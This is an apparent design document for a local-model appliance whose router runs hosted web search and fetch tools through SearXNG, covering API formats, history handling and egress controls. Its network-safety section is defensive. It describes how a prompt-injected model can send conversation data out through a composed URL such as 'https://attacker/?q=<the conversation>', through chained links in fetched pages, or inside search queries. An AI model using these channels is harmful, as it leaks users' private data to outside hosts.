# Hosted tools: web search and fetch from the appliance

Recorded 2027-01-01, as a design pass; nothing here is built. It depends on two things
designed in `inputs.md` -- prefix-stable transforms, and converters in containers of their own
-- and adds the structural piece neither has: a tool loop run by the router.

## Why the appliance, and not the harness

The cloud APIs offer web search as a **hosted tool**: the client declares it, the provider
runs the searches inside the request, and the reply comes back with results and citations in
it. Harnesses built for local models can configure search themselves, but each does it its
own way -- often an involved setup, or a sign-up with a cloud search service, which gives back
some of what a local stack was for. Harnesses built for one cloud API can be pointed at a
local endpoint and then simply lose search, or get it back only through an MCP server the user
has to configure by hand, per harness. An appliance that answers the hosted-tool contract
gives every harness that declares the tool search with no setup at all, and the harnesses that
cannot declare it lose nothing.

What is declared, and how:

| API | declared as | the reply carries |
|---|---|---|
| Messages | a server tool, `web_search_*` (and `web_fetch_*`) in `tools`, with `max_uses` and domain filters | `server_tool_use` and `web_search_tool_result` blocks -- results as `encrypted_content`, which the client sends back on later turns -- and citations on text |
| Responses | `{"type": "web_search"}` in `tools` | `web_search_call` output items, and `url_citation` annotations |
| Chat completions | `web_search_options`, for search models only | `url_citation` annotations; no record of the searches |
| LiteLLM discovery | `supports_web_search` in `/model/info` | -- |

Who asks for it, as far as is known: Claude Code's WebSearch is a Messages server tool, and
without a gateway that answers it, it is unavailable on any endpoint but Anthropic's. Its exact
request (tool version, `tool_choice`, whether it is a separate request) is undocumented, and is
to be captured through the router before anything is built. Claude Code's WebFetch, by
contrast, fetches from the client, after sending the hostname to `api.anthropic.com` for a
blocklist check that `ANTHROPIC_BASE_URL` does not redirect (`skipWebFetchPreflight` turns it
off) -- so for Claude Code, search is the part the appliance has to supply. Codex asks for
Responses' `web_search`, but for a custom provider only once it is told the provider can
(`supports_standalone_web_search`, off by default, and still marked in development).

**Prior art: LiteLLM's `websearch_interception`**, which does this for providers without
hosted search, SearXNG among its backends. Its bug history is a list of the hard parts: the
whole user message sent as the query (Claude Code's "Perform a web search for the query:"
prefix included); the follow-up request carrying parameters twice and failing; the answer
streamed twice after a retry; a forced `tool_choice` not translated; domain filters ignored.
Each is a place where the loop below has to be exact. It is not reused because the router
already owns the rewrite it would have to sit in front of, and putting a second proxy in the
path would split what the router guarantees (the scrub, modes, efforts) across two processes.

## The loop in the router

For a request that declares a hosted tool, the router stops being a relay and runs the tool
loop itself:

1. **The declaration becomes a function the model can call.** The hosted tool is replaced by a
   function definition -- a fixed, versioned description and schema under a name no client
   tool can take -- and the engine renders it with the model's own tool template. Only
   configurations with a tool parser can do this; for the rest the tool is refused by name, not
   silently dropped. The definition is a transform in the `inputs.md` sense: byte-stable for a
   version, so the prompt's tools section renders identically on every turn.
2. **The engine's reply is read, not relayed.** Text streams to the client as it arrives. A
   call to a hosted tool is held back, executed by the router, and appended to the conversation
   as the model's call and its result; the request goes to the engine again, with the same mode
   and effort applied as the first time. A call to one of the client's own tools ends the loop
   and goes to the client as usual; a turn calling both runs the router's first and then returns
   the client's.
3. **Bounded.** The declaration's own limit (`max_uses`) and an appliance ceiling, whichever is
   lower; when the limit is reached the tool's result says so and the model is left to answer.
   Searches are counted where the API has a place for it
   (`usage.server_tool_use.web_search_requests`).
4. **Shown as the API shows it.** Each search is emitted as it happens -- a `web_search_call`
   item with its status events on Responses, a `server_tool_use` block followed by a
   `web_search_tool_result` block on Messages -- so the harness shows "searching..." while it
   waits. This is also the first case where the router can say what a long wait is waiting on,
   which `TODO: request-progress` wants generally.
5. **A failed search is the model's to handle.** Unlike a transform, which refuses the request
   rather than change what the model is shown, a tool call that fails mid-generation is answered
   with the error as its result (Messages has `web_search_tool_result_error` for exactly this):
   inside a turn, a model that is told search is unavailable does better than a request that
   fails after streaming half an answer.

This makes the router, for these requests only, an SSE parser and producer rather than a byte
relay with a rename. That is the bulk of the work, done once per API, and the reason to start
with one API rather than three.

### History, and what a reference must not be

On the next turn, the client resends the conversation, searches included, in its API's form,
and the router renders them back into the calls and results the engine saw -- deterministically,
so the prefix holds. How much survives depends on what the API carries:

- **Messages carries the results**, in `encrypted_content`, opaque to the client. The router
  puts the results themselves there, sealed with authenticated encryption under a key of the
  box's -- self-contained, so a later turn needs no server-side state to render them, and
  sealed so that what the router renders as a search result is one it produced. What it must
  never be is a **reference** to results kept server-side: that is a cache key a client can
  name, and the media `uuid` was exactly that (`inputs.md`, "the media cache key was
  client-chosen").
- **Responses does not carry them**: a `web_search_call` item records the query, not what came
  back. Rendering a later turn faithfully needs the results stored per key, which is stored
  state owned by a key -- refused for responses until keys can own it, and the same wait here.
  Until then, the call is rendered with its query and a note that results are not retained:
  the model keeps its own answer, which cited them, and loses the results themselves.
- **Chat completions carries nothing**, as with OpenAI's own search models: the next turn has
  the answer and its citations, not the search.

Where results are lost, the previous turn's tail misses the prefix cache -- once, for the part
after the search -- which is the accepted cost.

### Chat-completion clients that cannot ask

Chat completions has no way to declare a hosted tool for an ordinary model. An intent could
offer search to every client regardless -- the function injected into every request -- but that
changes the prompt for clients that never asked, competes with harnesses' own search tools, and
loses its results every turn. So: off, as a per-intent option for the harness that has nothing
else, and never the default.

### MCP, as well, once the backend exists

An MCP endpoint over the same backend, behind the key, is cheap once search exists, and serves
harnesses that take MCP servers but not hosted tools. It is the fallback, not the design: it is
per-harness setup, which is what the hosted tool exists to avoid.

## The search backend

**SearXNG**, in a container of its own beside the converter. It is a metasearch engine: it
queries other engines and merges their results, with no index of its own. Licensed AGPL-3.0,
which binds whoever offers a *modified* version over a network; run unmodified from its
upstream image, as a separate service only the router calls, that obligation is met by pointing
at upstream's source -- to be confirmed against its repository, as with the converters. Its
JSON API is off by default (`search.formats` must include `json`), and its limiter, which exists
for public instances, is off here since only the router reaches it.

Its quality is its engines': results depend on upstream engines tolerating it, and the large
ones rate-limit or challenge automated traffic. A home box's low volume from a residential
address fares well enough; a configured set of engines that tolerate metasearch (the project
documents which) fares better than the defaults. So the backend is an interface with SearXNG as
the bundled default, and a cloud search API with the user's own key (Brave, Tavily and similar)
as the alternative for someone who prefers it -- a choice the user makes knowingly, not the
appliance's default.

**Fetch is a second service, split in two.** Messages' `web_fetch` and any fetch offered to
chat clients need a page fetched and turned into text. Those are separated by what each needs:
a **fetcher**, with network access and nothing else, which returns bytes; and the
**converter** from `inputs.md`, with no network at all, which turns them into Markdown (HTML is
one of Docling's formats). The component that parses hostile bytes never has a network, and
the one with a network never parses them. Fetch comes after search: Claude Code, the clearest
consumer, fetches for itself.

## Network safety

The backend needs the internet, because that is its job; what it must not reach is anything
else.

- **Public addresses only.** Every connection the search and fetch services make goes through
  one egress proxy that refuses loopback, private (RFC 1918), CGNAT, link-local -- the cloud
  metadata address among them -- unique-local and multicast addresses, IPv4-mapped IPv6 forms
  included; checked **after** resolution and connected to the address that was checked, so a
  DNS answer that changes between check and connect (rebinding) gains nothing; and checked again
  at every redirect. SearXNG takes an outgoing proxy in its settings; the fetcher is written to
  have no other route. Container networking is the second layer: the services have no route to
  the compose network but the router's calls in. Which proxy (Stripe's Smokescreen is the
  established one) and its license are to be settled with the prototype.
- **Fetch only URLs the conversation already has.** A URL the user wrote, or one a search or
  fetch in the same conversation returned -- never one the model composed, since composing a URL
  is how a prompt injection carries private data out (`https://attacker/?q=<the conversation>`).
  This is Anthropic's rule for `web_fetch`, and its July 2026 bypass is the refinement: links
  found *inside* fetched pages do not count, or a chain of pages can spell out any URL. The
  router checks it against the request's own messages, since it keeps no conversation state.
- **Search queries are an outbound channel too**, and cannot be closed the same way: a query is
  composed by the model by definition, and a prompt-injected model can put what it has read into
  one. Only lessened -- a length cap on queries -- never prevented. This, with untrusted content
  coming in and private data in context, is the whole exfiltration risk of tool use, and it is
  why the feature is off until the user turns it on, per intent, and API keys carry it as a
  scope of their own.
- **Results are untrusted text**, entering as tool results, never as instructions: markup
  stripped, each result and the total capped in tokens.
- **Said plainly where it is turned on:** queries leave the box, to the engines SearXNG asks,
  from the box's address -- SearXNG strips what identifies the client, but the engines see the
  address and the query.

## Discovery

`supports_web_search` in `/model/info` where the feature is on, the configuration has a tool
parser, and the key's scope includes it. The setup that remains per harness is a flag, not an
integration: Codex's provider flag; for Claude Code, nothing for search, and
`skipWebFetchPreflight` on a box that should not call Anthropic at all.

## Order of work

A follow-on to the document pipeline (`inputs.md`), whose transforms and converter container it
builds on.

1. **Capture** what Claude Code and Codex send, through the router, before designing the loop
   against guesses.
2. **The backend**: SearXNG and the egress proxy in the compose, the search interface, the
   network rules -- no GPU, no engine.
3. **The loop on Messages** (`TODO: hosted-tools`), where the clearest consumer is and where
   history can be carried whole; then Responses, then the opt-in for chat completions.
4. **Fetch**, with the conversation-URL rule.
